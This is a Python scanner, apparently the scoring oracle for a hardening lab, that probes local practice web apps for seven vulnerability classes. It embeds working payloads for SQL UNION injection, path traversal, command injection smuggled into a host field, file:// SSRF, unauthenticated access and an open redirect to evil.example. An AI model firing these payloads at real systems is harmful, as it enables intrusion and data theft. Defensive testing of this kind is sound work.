#!/usr/bin/env python3
"""
scan.py — VibeSec Harden Loop oracle scanner.

Black-box-measures which of the 7 HTTP-exploitable vulnerability classes are
still reachable on a running MiniDesk / MiniShop target. This is the
measurement core of the harden loop: it reports reachable_flags per round so
you can watch the count fall as the generator is hardened.

Usage:
    python3 scan.py --app minidesk --base http://127.0.0.1:8000 --site-dir /path/to/site
    python3 scan.py --app minishop --base http://127.0.0.1:8000 --site-dir /path/to/shop

Exit code = number of classes still vulnerable (0 == fully hardened).
Prints a per-class table and a JSON summary line.
"""
import argparse, json, os, sys, urllib.parse
import requests

# Per-app endpoint map. Same 7 classes, different routes/field names/column count.
APPS = {
    "minidesk": dict(search="/search", search_cols=3, item="/note/6", admin="/admin",
                     download="/download", dl_param="file", fetch="/profile", fetch_param="url",
                     cmd="/tools/ping", cmd_param="host", login="/login"),
    "minishop": dict(search="/search", search_cols=4, item="/order/6", admin="/admin",
                     download="/invoice", dl_param="file", fetch="/import", fetch_param="url",
                     cmd="/tools/track", cmd_param="host", login="/login"),
}

def has_flag(text, token):
    return text and ("NMLAB{" in text) and (token in text)

def union_payload(cols, secret_pos):
    parts = []
    for i in range(cols):
        parts.append("(SELECT value FROM secrets)" if i == secret_pos else str(i + 1))
    return "zzzq' UNION SELECT " + ",".join(parts) + "-- -"

def scan(app, base, site_dir):
    e = APPS[app]; S = requests.Session(); S.trust_env = False
    res = {}

    # 1) SQLi — try UNION with secret in each column position
    sqli = False
    for pos in range(e["search_cols"]):
        try:
            r = S.get(base + e["search"], params={"q": union_payload(e["search_cols"], pos)}, timeout=6)
            if has_flag(r.text, "sqli"): sqli = True; break
        except Exception: pass
    res["sqli"] = sqli

    # 2) IDOR — private item by id, no auth
    try: res["idor"] = has_flag(S.get(base + e["item"], timeout=6).text, "idor")
    except Exception: res["idor"] = False

    # 3) BAC — admin page, no auth
    try: res["bac"] = has_flag(S.get(base + e["admin"], timeout=6).text, "bac")
    except Exception: res["bac"] = False

    # 4) Path traversal / LFI
    try:
        r = S.get(base + e["download"], params={e["dl_param"]: "../lfi_flag.txt"}, timeout=6)
        res["lfi"] = has_flag(r.text, "lfi")
    except Exception: res["lfi"] = False

    # 5) Command injection
    try:
        r = S.post(base + e["cmd"], data={e["cmd_param"]: "127.0.0.1; cat cmdi_flag.txt"}, timeout=8)
        res["cmdi"] = has_flag(r.text, "cmdi")
    except Exception: res["cmdi"] = False

    # register a throwaway user (works even after bcrypt is added)
    try:
        S.post(base + "/register", data={"username": "scan_u", "password": "scan_p"}, timeout=6)
        S.post(base + e["login"], data={"username": "scan_u", "password": "scan_p"}, timeout=6)
    except Exception: pass

    # 6) SSRF — fetch a local file via the import feature
    ssrf_abs = os.path.join(os.path.abspath(site_dir), "instance", "ssrf_flag.txt")
    try:
        r = S.post(base + e["fetch"], data={e["fetch_param"]: "file://" + ssrf_abs}, timeout=8)
        res["ssrf"] = has_flag(r.text, "ssrf")
    except Exception: res["ssrf"] = False

    # 7) Open redirect — login with external next
    redir = False
    try:
        nxt = "https://evil.example/"
        r = S.post(base + e["login"] + "?next=" + urllib.parse.quote(nxt, safe=""),
                   data={"username": "scan_u", "password": "scan_p"}, allow_redirects=False, timeout=6)
        loc = r.headers.get("Location", "")
        redir = loc.startswith("http") and "evil.example" in loc
    except Exception: pass
    res["open_redirect"] = redir

    return res

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", required=True, choices=list(APPS))
    ap.add_argument("--base", default="http://127.0.0.1:8000")
    ap.add_argument("--site-dir", required=True, help="site directory (to locate instance/ssrf_flag.txt)")
    a = ap.parse_args()
    res = scan(a.app, a.base, a.site_dir)
    order = ["sqli", "idor", "bac", "lfi", "cmdi", "ssrf", "open_redirect"]
    print(f"\n  {a.app}  @ {a.base}")
    for k in order:
        print(f"    {k:14s} {'VULNERABLE' if res[k] else 'blocked'}")
    reachable = sum(1 for k in order if res[k])
    print(f"    {'-'*26}\n    reachable_vuln_classes = {reachable} / 7")
    print("JSON " + json.dumps({"app": a.app, "reachable": reachable, "classes": res}))
    sys.exit(reachable)

if __name__ == "__main__":
    main()
